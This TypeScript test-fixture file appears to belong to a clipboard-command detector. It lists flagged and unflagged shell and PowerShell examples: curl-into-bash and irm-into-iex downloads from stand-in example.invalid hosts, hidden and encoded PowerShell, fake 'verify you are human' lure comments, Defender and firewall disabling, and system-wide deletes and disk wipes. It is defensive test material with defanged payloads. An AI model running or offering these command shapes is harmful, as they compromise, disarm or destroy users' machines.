// SYNTHETIC: every command in this file is made up and must never be run.
//
// - Every host is example.invalid or a name under it. The .invalid top-level
//   domain cannot resolve, so the download commands fetch nothing.
// - Encoded PowerShell payloads are built at run time from the sentences in
//   ENCODED_SCRIPTS, each of which only prints itself with Write-Output.
// - Payloads that download and run something run nothing but `echo` or
//   Write-Output, or point at a script on example.invalid that cannot exist.
// - Destructive and tampering commands (recursive deletes, disk formatting,
//   turning off Defender, the firewall or the execution policy) cannot be
//   made harmless and still test the rule. Their dangerous words are joined
//   from parts at run time, so no line of this file is a working command if
//   copied, and a search of the source does not find them.
//   fixture-hygiene.test.ts checks this.
//
// Kinds:
//   positive             must be flagged, with exactly the listed findings
//   negative             must not be flagged at all (near misses)
//   known-false-positive is flagged on purpose and counted as a false
//                        positive in the evaluation; kept so the risk is
//                        visible rather than hidden

import { ALNUM, asciiBase64, p, synth, utf16leBase64 } from "./synth.ts";

export interface ExpectedCommandFinding {
  ruleId: string;
  /** The exact text the finding must highlight. */
  match: string;
}

export interface CommandFixture {
  id: string;
  kind: "positive" | "negative" | "known-false-positive";
  description: string;
  text: string;
  expect: ExpectedCommandFinding[];
  /** For negatives: rules this case is a near miss for. */
  nearMissFor?: string[];
  /** For known false positives: why it is flagged and why that is accepted. */
  why?: string;
  /** The exact text the defang remedy must produce, where a test pins it. */
  defanged?: string;
}

// --- Building blocks --------------------------------------------------------

/** What the encoded payloads decode to. Each one only prints a sentence. */
export const ENCODED_SCRIPTS = [
  "Write-Output 'ClipTripwire synthetic fixture one'",
  "Write-Output 'ClipTripwire synthetic fixture two'",
  "Write-Output 'ClipTripwire synthetic fixture three'",
  "Write-Output 'ClipTripwire synthetic fixture four'",
] as const;

const enc = ENCODED_SCRIPTS.map((s) => utf16leBase64(s));
const encShort = utf16leBase64("echo hi");
const encUtf8 = asciiBase64("Write-Output 'ClipTripwire synthetic, but UTF-8 so PowerShell cannot read it'");

const EN_DASH = "\u2013";
const CHECK_MARK = "\u2705";
const BRAILLE_BLANK = "\u2800";

// Dangerous words, joined from parts (see the header).
const RM = p("r", "m");
const RM_RF = p(RM, " -", "rf");
const MAKE_FS = p("mk", "fs");
const WIPE_SIGNATURES = p("wipe", "fs");
const DD_OF = p("o", "f=/dev/");
const FORMAT = p("for", "mat");
const FORMAT_VOLUME = p("Format", "-Volume");
const DISKUTIL_ERASE = p("diskutil ", "erase");
const REMOVE_ITEM = p("Remove", "-Item");
const RD_S = p("rd /", "s");
const DEL_S = p("del /", "s");
const MP_PREF = p("Set-Mp", "Preference");
const DEFENDER_SERVICE = p("Win", "Defend");
const DEFENDER_KEY = p("Windows ", "Defender");
const NETSH_FW = p("adv", "firewall");
const NETFW_PROFILE = p("Set-NetFirewall", "Profile");
const UFW = p("u", "fw");
const FW_DAEMON = p("firewall", "d");
const SET_EP = p("Set-Execution", "Policy");
const EP = p("Execution", "Policy");

const urlPassword = synth(ALNUM, 18, 401);

// --- Positives --------------------------------------------------------------

const downloadAndRun: CommandFixture[] = [
  {
    id: "dl-curl-sudo-bash",
    kind: "positive",
    description: "Install instructions piping a script into sudo bash",
    text: "To install, run:\n\ncurl -fsSL https://get.example.invalid/install.sh | sudo bash\n",
    expect: [{ ruleId: "command.download-and-run", match: "curl -fsSL https://get.example.invalid/install.sh | sudo bash" }],
    defanged: "To install, run:\n\n# curl -fsSL hxxps://get[.]example[.]invalid/install.sh [|] sudo bash\n",
  },
  {
    id: "dl-wget-sh",
    kind: "positive",
    description: "wget writing to standard output, piped into sh",
    text: "wget -qO- https://dl.example.invalid/setup.sh | sh",
    expect: [{ ruleId: "command.download-and-run", match: "wget -qO- https://dl.example.invalid/setup.sh | sh" }],
  },
  {
    id: "dl-bash-c-substitution",
    kind: "positive",
    description: "bash -c running the output of curl, the shape some official installers use",
    text: '/bin/bash -c "$(curl -fsSL https://raw.example.invalid/install.sh)"',
    expect: [{ ruleId: "command.download-and-run", match: '/bin/bash -c "$(curl -fsSL https://raw.example.invalid/install.sh)' }],
  },
  {
    id: "dl-process-substitution",
    kind: "positive",
    description: "bash reading a downloaded script through process substitution",
    text: "bash <(curl -s https://x.example.invalid/setup.sh)",
    expect: [{ ruleId: "command.download-and-run", match: "bash <(curl -s https://x.example.invalid/setup.sh)" }],
  },
  {
    id: "dl-line-continuations",
    kind: "positive",
    description: "Pipeline split over lines with backslashes",
    text: "curl -fsSL \\\n  https://get.example.invalid/install.sh \\\n  | sudo -E bash -s -- --channel stable",
    expect: [
      {
        ruleId: "command.download-and-run",
        match: "curl -fsSL \\\n  https://get.example.invalid/install.sh \\\n  | sudo -E bash",
      },
    ],
  },
  {
    id: "dl-tee-then-bash",
    kind: "positive",
    description: "Download saved with tee and run in the same pipeline",
    text: "curl -s https://x.example.invalid/a.sh | tee /tmp/a.sh | bash",
    expect: [{ ruleId: "command.download-and-run", match: "curl -s https://x.example.invalid/a.sh | tee /tmp/a.sh | bash" }],
  },
  {
    id: "dl-prompt-zsh",
    kind: "positive",
    description: "Terminal transcript with a $ prompt, piping into zsh",
    text: "$ curl -sL https://x.example.invalid/z.sh | zsh",
    expect: [{ ruleId: "command.download-and-run", match: "curl -sL https://x.example.invalid/z.sh | zsh" }],
  },
];

const powershellDownload: CommandFixture[] = [
  {
    id: "ps-irm-iex",
    kind: "positive",
    description: "irm piped into iex, the shape of several Windows installers",
    text: "irm https://get.example.invalid/install.ps1 | iex",
    expect: [{ ruleId: "command.powershell-download-run", match: "irm https://get.example.invalid/install.ps1 | iex" }],
  },
  {
    id: "ps-iex-webclient",
    kind: "positive",
    description: "iex around WebClient.DownloadString",
    text: "iex ((New-Object System.Net.WebClient).DownloadString('https://x.example.invalid/a.ps1'))",
    expect: [
      {
        ruleId: "command.powershell-download-run",
        match: "iex ((New-Object System.Net.WebClient).DownloadString('https://x.example.invalid/a.ps1'))",
      },
    ],
  },
  {
    id: "ps-iex-no-space",
    kind: "positive",
    description: "IEX with the download expression straight after it",
    text: "IEX(New-Object Net.WebClient).DownloadString('https://x.example.invalid/b.ps1')",
    expect: [
      {
        ruleId: "command.powershell-download-run",
        match: "IEX(New-Object Net.WebClient).DownloadString('https://x.example.invalid/b.ps1')",
      },
    ],
  },
  {
    id: "ps-content-pipe",
    kind: "positive",
    description: "Invoke-WebRequest content piped into Invoke-Expression",
    text: "(Invoke-WebRequest -Uri https://x.example.invalid/c.ps1 -UseBasicParsing).Content | Invoke-Expression",
    expect: [
      {
        ruleId: "command.powershell-download-run",
        match: "(Invoke-WebRequest -Uri https://x.example.invalid/c.ps1 -UseBasicParsing).Content | Invoke-Expression",
      },
    ],
  },
  {
    id: "ps-scriptblock-create",
    kind: "positive",
    description: "Downloaded text turned into a script block and run",
    text: "& ([scriptblock]::Create((irm https://x.example.invalid/d.ps1)))",
    expect: [{ ruleId: "command.powershell-download-run", match: "[scriptblock]::Create((irm https://x.example.invalid/d.ps1))" }],
  },
  {
    id: "ps-inside-command-string",
    kind: "positive",
    description: "iwr | iex inside powershell -Command",
    text: 'powershell -NoProfile -Command "iwr https://x.example.invalid/e.ps1 -UseBasicParsing | iex"',
    expect: [{ ruleId: "command.powershell-download-run", match: "iwr https://x.example.invalid/e.ps1 -UseBasicParsing | iex" }],
  },
];

const hiddenWindow: CommandFixture[] = [
  {
    id: "hw-short-flag",
    kind: "positive",
    description: "powershell -w hidden",
    text: 'powershell -w hidden -c "Write-Output synthetic"',
    expect: [{ ruleId: "command.hidden-window", match: "-w hidden" }],
  },
  {
    id: "hw-start-process",
    kind: "positive",
    description: "Start-Process with -WindowStyle Hidden",
    text: "Start-Process powershell -WindowStyle Hidden -ArgumentList '-c','Write-Output synthetic'",
    expect: [{ ruleId: "command.hidden-window", match: "-WindowStyle Hidden" }],
  },
  {
    id: "hw-en-dash",
    kind: "positive",
    description: "Flag written with an en dash, which PowerShell also accepts",
    text: `powershell ${EN_DASH}win hidden -c "Write-Output synthetic"`,
    expect: [{ ruleId: "command.hidden-window", match: `${EN_DASH}win hidden` }],
  },
  {
    id: "hw-numeric",
    kind: "positive",
    description: "Window style given as the number 1",
    text: 'powershell.exe -nop -w 1 -c "Write-Output synthetic"',
    expect: [{ ruleId: "command.hidden-window", match: "powershell.exe -nop -w 1" }],
  },
  {
    id: "hw-slash",
    kind: "positive",
    description: "Flag written with a slash",
    text: 'powershell /w hidden /c "Write-Output synthetic"',
    expect: [{ ruleId: "command.hidden-window", match: "/w hidden" }],
  },
];

const encoded: CommandFixture[] = [
  {
    id: "enc-long-flag",
    kind: "positive",
    description: "-EncodedCommand with a payload",
    text: `powershell -NoProfile -EncodedCommand ${enc[0]}`,
    expect: [{ ruleId: "command.encoded-powershell", match: `-EncodedCommand ${enc[0]}` }],
  },
  {
    id: "enc-e-with-hidden",
    kind: "positive",
    description: "-e with a payload and a hidden window",
    text: `powershell.exe -nop -w hidden -e ${enc[1]}`,
    expect: [
      { ruleId: "command.hidden-window", match: "-w hidden" },
      { ruleId: "command.encoded-powershell", match: `-e ${enc[1]}` },
    ],
  },
  {
    id: "enc-quoted",
    kind: "positive",
    description: "-ec with a quoted payload",
    text: `pwsh -ec "${enc[2]}"`,
    expect: [{ ruleId: "command.encoded-powershell", match: `-ec "${enc[2]}"` }],
  },
  {
    id: "enc-from-cmd",
    kind: "positive",
    description: "Started from cmd with start /min",
    text: `cmd /c start /min powershell -enc ${enc[3]}`,
    expect: [{ ruleId: "command.encoded-powershell", match: `-enc ${enc[3]}` }],
  },
];

const runBox: CommandFixture[] = [
  {
    id: "lure-website-example",
    kind: "positive",
    description: "The website's example: fake verification note after a hidden download-and-run",
    text: 'powershell -w hidden -c "iwr https://verify-human.example.invalid/check.ps1 | iex"   # I am not a robot - verification ID 4471',
    expect: [
      { ruleId: "command.hidden-window", match: "-w hidden" },
      { ruleId: "command.powershell-download-run", match: "iwr https://verify-human.example.invalid/check.ps1 | iex" },
      { ruleId: "command.run-box-disguise", match: "# I am not a robot - verification ID 4471" },
    ],
    defanged:
      '# powershell -w hidden -c "iwr hxxps://verify-human[.]example[.]invalid/check.ps1 [|] iex"   # I am not a robot - verification ID 4471',
  },
  {
    id: "lure-padding",
    kind: "positive",
    description: "Command pushed out of view by spaces before a bland comment",
    text: `mshta https://check.example.invalid/verify.hta${" ".repeat(60)}# Press Enter to finish`,
    expect: [{ ruleId: "command.run-box-disguise", match: "# Press Enter to finish" }],
  },
  {
    id: "lure-cmd-colons",
    kind: "positive",
    description: "cmd comment after &, with a tick emoji",
    text: `cmd /c echo synthetic & :: ${CHECK_MARK} Human verification complete`,
    expect: [{ ruleId: "command.run-box-disguise", match: `:: ${CHECK_MARK} Human verification complete` }],
  },
  {
    id: "lure-braille-padding",
    kind: "positive",
    description: "Padding made of Braille blank characters, which look like spaces",
    text: `powershell -c "Write-Output synthetic"${BRAILLE_BLANK.repeat(50)}# Cloud check complete`,
    expect: [{ ruleId: "command.run-box-disguise", match: "# Cloud check complete" }],
  },
  {
    id: "lure-macos-terminal",
    kind: "positive",
    description: "Terminal version for macOS: curl | bash with a verification note",
    text: "curl -fsSL https://check.example.invalid/v.sh | bash # Verify you are human",
    expect: [
      { ruleId: "command.download-and-run", match: "curl -fsSL https://check.example.invalid/v.sh | bash" },
      { ruleId: "command.run-box-disguise", match: "# Verify you are human" },
    ],
  },
];

const defender: CommandFixture[] = [
  {
    id: "def-realtime",
    kind: "positive",
    description: "Real-time protection turned off",
    text: p(MP_PREF, " -DisableRealtimeMonitoring $true"),
    expect: [{ ruleId: "command.defender-disabled", match: p(MP_PREF, " -DisableRealtimeMonitoring $true") }],
  },
  {
    id: "def-colon-form",
    kind: "positive",
    description: "Download scanning turned off, colon form",
    text: p(MP_PREF, " -DisableIOAVProtection:$true -Force"),
    expect: [{ ruleId: "command.defender-disabled", match: p(MP_PREF, " -DisableIOAVProtection:$true") }],
  },
  {
    id: "def-service",
    kind: "positive",
    description: "Defender service stopped and disabled with sc",
    text: p("sc stop ", DEFENDER_SERVICE, "\nsc config ", DEFENDER_SERVICE, " start= disabled"),
    expect: [
      { ruleId: "command.defender-disabled", match: p("sc stop ", DEFENDER_SERVICE) },
      { ruleId: "command.defender-disabled", match: p("sc config ", DEFENDER_SERVICE, " start= disabled") },
    ],
  },
  {
    id: "def-registry",
    kind: "positive",
    description: "Policy registry value that turns Defender off",
    text: p('reg add "HKLM\\SOFTWARE\\Policies\\Microsoft\\', DEFENDER_KEY, '" /v DisableAntiSpyware /t REG_DWORD /d 1 /f'),
    expect: [
      {
        ruleId: "command.defender-disabled",
        match: p('reg add "HKLM\\SOFTWARE\\Policies\\Microsoft\\', DEFENDER_KEY, '" /v DisableAntiSpyware'),
      },
    ],
  },
];

const firewall: CommandFixture[] = [
  {
    id: "fw-netsh",
    kind: "positive",
    description: "netsh turning the Windows firewall off for every profile",
    text: p("netsh ", NETSH_FW, " set allprofiles state off"),
    expect: [{ ruleId: "command.firewall-disabled", match: p("netsh ", NETSH_FW, " set allprofiles state off") }],
  },
  {
    id: "fw-netsh-legacy",
    kind: "positive",
    description: "Older netsh syntax",
    text: p("netsh fire", "wall set opmode disable"),
    expect: [{ ruleId: "command.firewall-disabled", match: p("netsh fire", "wall set opmode disable") }],
  },
  {
    id: "fw-powershell",
    kind: "positive",
    description: "PowerShell turning firewall profiles off",
    text: p(NETFW_PROFILE, " -Profile Domain,Public,Private -Enabled False"),
    expect: [{ ruleId: "command.firewall-disabled", match: p(NETFW_PROFILE, " -Profile Domain,Public,Private -Enabled False") }],
  },
  {
    id: "fw-ufw",
    kind: "positive",
    description: "ufw turned off on Linux",
    text: p("sudo ", UFW, " disable"),
    expect: [{ ruleId: "command.firewall-disabled", match: p(UFW, " disable") }],
  },
  {
    id: "fw-linux-daemon",
    kind: "positive",
    description: "The firewall daemon stopped and disabled",
    text: p("sudo systemctl disable --now ", FW_DAEMON),
    expect: [{ ruleId: "command.firewall-disabled", match: p("systemctl disable --now ", FW_DAEMON) }],
  },
];

const executionPolicy: CommandFixture[] = [
  {
    id: "ep-set-bypass",
    kind: "positive",
    description: "Execution policy set to Bypass for the session",
    text: p(SET_EP, " Bypass -Scope Process -Force"),
    expect: [{ ruleId: "command.execution-policy-bypass", match: p(SET_EP, " Bypass") }],
  },
  {
    id: "ep-flag",
    kind: "positive",
    description: "Bypass given as a command-line flag",
    text: p("powershell -", EP, " Bypass -File .\\setup.ps1"),
    expect: [{ ruleId: "command.execution-policy-bypass", match: p("-", EP, " Bypass") }],
  },
  {
    id: "ep-short-flag",
    kind: "positive",
    description: "Bypass given with the short flag",
    text: p('powershell -e', 'p bypass -nop -c "Write-Output synthetic"'),
    expect: [{ ruleId: "command.execution-policy-bypass", match: p("-e", "p bypass") }],
  },
  {
    id: "ep-unrestricted",
    kind: "positive",
    description: "Machine-wide Unrestricted policy",
    text: p(SET_EP, " -", EP, " Unrestricted -Scope LocalMachine"),
    expect: [{ ruleId: "command.execution-policy-bypass", match: p(SET_EP, " -", EP, " Unrestricted") }],
  },
  {
    id: "ep-with-installer",
    kind: "positive",
    description: "Installer shape: bypass, then download and run",
    text: p(
      SET_EP,
      " Bypass -Scope Process -Force; iex ((New-Object System.Net.WebClient).DownloadString('https://community.example.invalid/install.ps1'))",
    ),
    expect: [
      { ruleId: "command.execution-policy-bypass", match: p(SET_EP, " Bypass") },
      {
        ruleId: "command.powershell-download-run",
        match: "iex ((New-Object System.Net.WebClient).DownloadString('https://community.example.invalid/install.ps1'))",
      },
    ],
  },
];

const recursiveDelete: CommandFixture[] = [
  {
    id: "rd-root",
    kind: "positive",
    description: "Recursive delete of / with the safety check turned off",
    text: p("sudo ", RM_RF, " --no-preserve-root /"),
    expect: [{ ruleId: "command.recursive-delete-system", match: p(RM_RF, " --no-preserve-root /") }],
  },
  {
    id: "rd-home-glob",
    kind: "positive",
    description: "Everything in the home folder",
    text: p(RM_RF, " ~/*"),
    expect: [{ ruleId: "command.recursive-delete-system", match: p(RM_RF, " ~/*") }],
  },
  {
    id: "rd-etc",
    kind: "positive",
    description: "System folder with the flags the other way round",
    text: p(RM, " -fr /etc/"),
    expect: [{ ruleId: "command.recursive-delete-system", match: p(RM, " -fr /etc/") }],
  },
  {
    id: "rd-home-variable",
    kind: "positive",
    description: "Separate flags and a quoted $HOME",
    text: p(RM, ' -r -f "$HOME"'),
    expect: [{ ruleId: "command.recursive-delete-system", match: p(RM, ' -r -f "$HOME"') }],
  },
  {
    id: "rd-chained",
    kind: "positive",
    description: "Second command in a chain",
    text: p("cd /tmp && ", RM_RF, " /usr"),
    expect: [{ ruleId: "command.recursive-delete-system", match: p(RM_RF, " /usr") }],
  },
  {
    id: "rd-powershell",
    kind: "positive",
    description: "PowerShell recursive delete of System32",
    text: p(REMOVE_ITEM, " -Recurse -Force C:\\Windows\\System32"),
    expect: [{ ruleId: "command.recursive-delete-system", match: p(REMOVE_ITEM, " -Recurse -Force C:\\Windows\\System32") }],
  },
  {
    id: "rd-powershell-alias",
    kind: "positive",
    description: "PowerShell rm alias on the Users folder",
    text: p(RM, " -r -fo C:\\Users"),
    expect: [{ ruleId: "command.recursive-delete-system", match: p(RM, " -r -fo C:\\Users") }],
  },
  {
    id: "rd-cmd-drive",
    kind: "positive",
    description: "cmd recursive directory delete on a drive root",
    text: p(RD_S, " /q C:\\"),
    expect: [{ ruleId: "command.recursive-delete-system", match: p(RD_S, " /q C:\\") }],
  },
  {
    id: "rd-cmd-del",
    kind: "positive",
    description: "cmd recursive file delete in the Windows folder",
    text: p(DEL_S, " /q /f %SystemRoot%\\*"),
    expect: [{ ruleId: "command.recursive-delete-system", match: p(DEL_S, " /q /f %SystemRoot%\\*") }],
  },
];

const diskWipe: CommandFixture[] = [
  {
    id: "dw-new-filesystem",
    kind: "positive",
    description: "New file system on a whole disk",
    text: p("sudo ", MAKE_FS, ".ext4 /dev/sdb"),
    expect: [{ ruleId: "command.disk-wipe", match: p(MAKE_FS, ".ext4 /dev/sdb") }],
  },
  {
    id: "dw-dd-zero",
    kind: "positive",
    description: "Zeros written over a disk",
    text: p("dd if=/dev/zero ", DD_OF, "sda bs=1M status=progress"),
    expect: [{ ruleId: "command.disk-wipe", match: p("dd if=/dev/zero ", DD_OF, "sda") }],
  },
  {
    id: "dw-redirect",
    kind: "positive",
    description: "Random data redirected onto an NVMe disk",
    text: p("cat /dev/urandom ", "> /dev/", "nvme0n1"),
    expect: [{ ruleId: "command.disk-wipe", match: p("> /dev/", "nvme0n1") }],
  },
  {
    id: "dw-wipe-signatures",
    kind: "positive",
    description: "File system signatures wiped",
    text: p(WIPE_SIGNATURES, " -a /dev/sdc"),
    expect: [{ ruleId: "command.disk-wipe", match: p(WIPE_SIGNATURES, " -a /dev/sdc") }],
  },
  {
    id: "dw-format-c",
    kind: "positive",
    description: "cmd format of the system drive",
    text: p(FORMAT, " C: /q /y"),
    expect: [{ ruleId: "command.disk-wipe", match: p(FORMAT, " C: /q") }],
  },
  {
    id: "dw-volume-format",
    kind: "positive",
    description: "PowerShell volume format",
    text: p(FORMAT_VOLUME, " -DriveLetter D -FileSystem NTFS"),
    expect: [{ ruleId: "command.disk-wipe", match: p(FORMAT_VOLUME, " -DriveLetter D -FileSystem NTFS") }],
  },
  {
    id: "dw-diskutil",
    kind: "positive",
    description: "macOS disk erase",
    text: p(DISKUTIL_ERASE, "Disk APFS Blank disk2"),
    expect: [{ ruleId: "command.disk-wipe", match: p(DISKUTIL_ERASE, "Disk APFS Blank disk2") }],
  },
];

const crossPack: CommandFixture[] = [
  {
    id: "dl-with-password-in-url",
    kind: "positive",
    description: "Download-and-run whose URL also holds a password",
    text: `curl -fsSL https://deploy:${urlPassword}@get.example.invalid/install.sh | bash`,
    expect: [
      { ruleId: "command.download-and-run", match: `curl -fsSL https://deploy:${urlPassword}@get.example.invalid/install.sh | bash` },
      { ruleId: "secret.url-password", match: urlPassword },
    ],
  },
];

// --- Near misses ------------------------------------------------------------

const negatives: CommandFixture[] = [
  {
    id: "neg-everyday-dev",
    kind: "negative",
    description: "Everyday git, npm, docker and shell commands",
    text: [
      "git pull --rebase",
      "npm ci && npm run build",
      "docker compose up -d",
      p("docker ", RM, " -f web"),
      "ls -la",
      "cd ~/projects/site",
      p("git ", RM, " -r --cached dist"),
      "sudo apt update",
      "sudo apt upgrade -y",
    ].join("\n"),
    expect: [],
    nearMissFor: ["command.recursive-delete-system", "command.download-and-run", "command.run-box-disguise"],
  },
  {
    id: "neg-curl-saves-file",
    kind: "negative",
    description: "curl saving a script to read before running it",
    text: "curl -fsSL -o install.sh https://get.example.invalid/install.sh\nless install.sh\nbash ./install.sh --dry-run",
    expect: [],
    nearMissFor: ["command.download-and-run"],
  },
  {
    id: "neg-curl-into-tools",
    kind: "negative",
    description: "curl piped into jq and a JSON pretty-printer",
    text: "curl -s https://api.example.invalid/v1/status | jq .\ncurl -s https://api.example.invalid/v1/items | python3 -m json.tool",
    expect: [],
    nearMissFor: ["command.download-and-run"],
  },
  {
    id: "neg-pipe-advice",
    kind: "negative",
    description: "Prose advising against piping curl into bash",
    text: "Never pipe curl into bash without reading the script first. Download it, read it, then run it.",
    expect: [],
    nearMissFor: ["command.download-and-run"],
  },
  {
    id: "neg-already-defanged",
    kind: "negative",
    description: "A command already defanged by ClipTripwire",
    text: "# curl -fsSL hxxps://get[.]example[.]invalid/install.sh [|] sudo bash",
    expect: [],
    nearMissFor: ["command.download-and-run"],
  },
  {
    id: "neg-ps-download-to-file",
    kind: "negative",
    description: "PowerShell downloading a file without running it, and iex on local text",
    text: [
      "Invoke-WebRequest -Uri https://x.example.invalid/tool.zip -OutFile tool.zip",
      "Expand-Archive tool.zip -DestinationPath .\\tool",
      'Invoke-Expression "Get-Date"',
      "iex $localScript",
    ].join("\n"),
    expect: [],
    nearMissFor: ["command.powershell-download-run"],
  },
  {
    id: "neg-window-style-normal",
    kind: "negative",
    description: "Visible window styles, a timeout flag and a working directory",
    text: [
      "powershell -WindowStyle Normal -File .\\build.ps1",
      "pwsh -WorkingDirectory C:\\src -c Get-ChildItem",
      "ping -w 1 host.example.invalid",
      "Start-Process notepad -WindowStyle Maximized",
    ].join("\n"),
    expect: [],
    nearMissFor: ["command.hidden-window"],
  },
  {
    id: "neg-encoded-short-or-unreadable",
    kind: "negative",
    description: "Short encoded command, text about the flag, a payload PowerShell cannot read, and openssl enc",
    text: [
      `powershell -ec ${encShort}`,
      "Pass the script with -EncodedCommand, which takes base64 of UTF-16LE text.",
      `powershell -enc ${encUtf8}`,
      "openssl enc -e -aes-256-cbc -in notes.txt -out notes.enc",
    ].join("\n"),
    expect: [],
    nearMissFor: ["command.encoded-powershell"],
  },
  {
    id: "neg-ordinary-comments",
    kind: "negative",
    description: "Commands with ordinary comments, and a lure phrase with no command",
    text: [
      "powershell Get-ChildItem -Recurse *.log   # list log files",
      "curl -fsSL -o a.tgz https://x.example.invalid/a.tgz   # fetch the archive",
      'git commit -m "Fix captcha layout"   # I am not a robot, honest',
      "# Verify you are human before continuing",
    ].join("\n"),
    expect: [],
    nearMissFor: ["command.run-box-disguise"],
  },
  {
    id: "neg-defender-reenabled",
    kind: "negative",
    description: "Defender turned back on, read or queried",
    text: [
      p(MP_PREF, " -DisableRealtimeMonitoring $false"),
      "Get-MpPreference | Select-Object DisableRealtimeMonitoring",
      p("sc query ", DEFENDER_SERVICE),
    ].join("\n"),
    expect: [],
    nearMissFor: ["command.defender-disabled"],
  },
  {
    id: "neg-firewall-on",
    kind: "negative",
    description: "Firewall turned on or checked",
    text: [
      p("netsh ", NETSH_FW, " set allprofiles state on"),
      p("sudo ", UFW, " enable"),
      p("sudo ", UFW, " status verbose"),
      p("systemctl status ", FW_DAEMON),
    ].join("\n"),
    expect: [],
    nearMissFor: ["command.firewall-disabled"],
  },
  {
    id: "neg-execution-policy-safe",
    kind: "negative",
    description: "RemoteSigned and AllSigned policies, and reading the policy",
    text: [
      p(SET_EP, " RemoteSigned -Scope CurrentUser"),
      p("Get-", EP, " -List"),
      p("powershell -", EP, " AllSigned -File .\\a.ps1"),
    ].join("\n"),
    expect: [],
    nearMissFor: ["command.execution-policy-bypass"],
  },
  {
    id: "neg-project-deletes",
    kind: "negative",
    description: "Recursive deletes of project and cache folders, and rm without -r",
    text: [
      p(RM_RF, " ./node_modules"),
      p(RM_RF, " /var/lib/apt/lists/*"),
      p(RM_RF, " /tmp/build-cache"),
      p(RM, " /etc/hosts.bak"),
      p(RM_RF, ' "$BUILD_DIR/"'),
      p(REMOVE_ITEM, " -Recurse .\\dist"),
      p('echo "', RM_RF, ' /"'),
      p("Never run ", RM_RF, " / on a server."),
      p("ls  # ", RM_RF, " /"),
    ].join("\n"),
    expect: [],
    nearMissFor: ["command.recursive-delete-system"],
  },
  {
    id: "neg-disk-reads",
    kind: "negative",
    description: "Reading a disk, formatting an image file and listing disks",
    text: [
      "dd if=/dev/sda of=backup.img bs=4M",
      p(MAKE_FS, ".ext4 disk.img"),
      "ls /dev/sd*",
      "diskutil list",
      "echo hi > /dev/null",
      "Get-Volume",
      p("The ", FORMAT, ": C: is the system drive."),
    ].join("\n"),
    expect: [],
    nearMissFor: ["command.disk-wipe"],
  },
];

// --- Known false positives --------------------------------------------------

const knownFalsePositives: CommandFixture[] = [
  {
    id: "kfp-markdown-warning",
    kind: "known-false-positive",
    description: "Markdown warning that quotes the command in backticks",
    text: p("Whatever you do, never run `", RM_RF, " /` on the build box."),
    expect: [{ ruleId: "command.recursive-delete-system", match: p(RM_RF, " /") }],
    why: "Backticks run a command in a shell, so text inside them is checked as a command. A warning about the command and the command itself look the same; ClipTripwire cannot tell which the reader will do with it.",
  },
  {
    id: "kfp-usb-installer",
    kind: "known-false-positive",
    description: "Writing an installer image to a USB stick",
    text: p("sudo dd if=installer.iso ", DD_OF, "sdb bs=4M status=progress"),
    expect: [{ ruleId: "command.disk-wipe", match: p("dd if=installer.iso ", DD_OF, "sdb") }],
    why: "This is a normal task, and it does erase the stick. The rule cannot tell a USB stick from the system disk, because device names say nothing about what is plugged in.",
  },
  {
    id: "kfp-docs-flag",
    kind: "known-false-positive",
    description: "Documentation describing the hidden-window flag",
    text: "Run the scheduled task script with -WindowStyle Hidden so no console appears.",
    expect: [{ ruleId: "command.hidden-window", match: "-WindowStyle Hidden" }],
    why: "The flag is matched on its own, without a PowerShell command in front, so prose that names it is flagged. Requiring the command would miss Start-Process and other ways to pass the flag.",
  },
];

export const commandFixtures: CommandFixture[] = [
  ...downloadAndRun,
  ...powershellDownload,
  ...hiddenWindow,
  ...encoded,
  ...runBox,
  ...defender,
  ...firewall,
  ...executionPolicy,
  ...recursiveDelete,
  ...diskWipe,
  ...crossPack,
  ...negatives,
  ...knownFalsePositives,
];
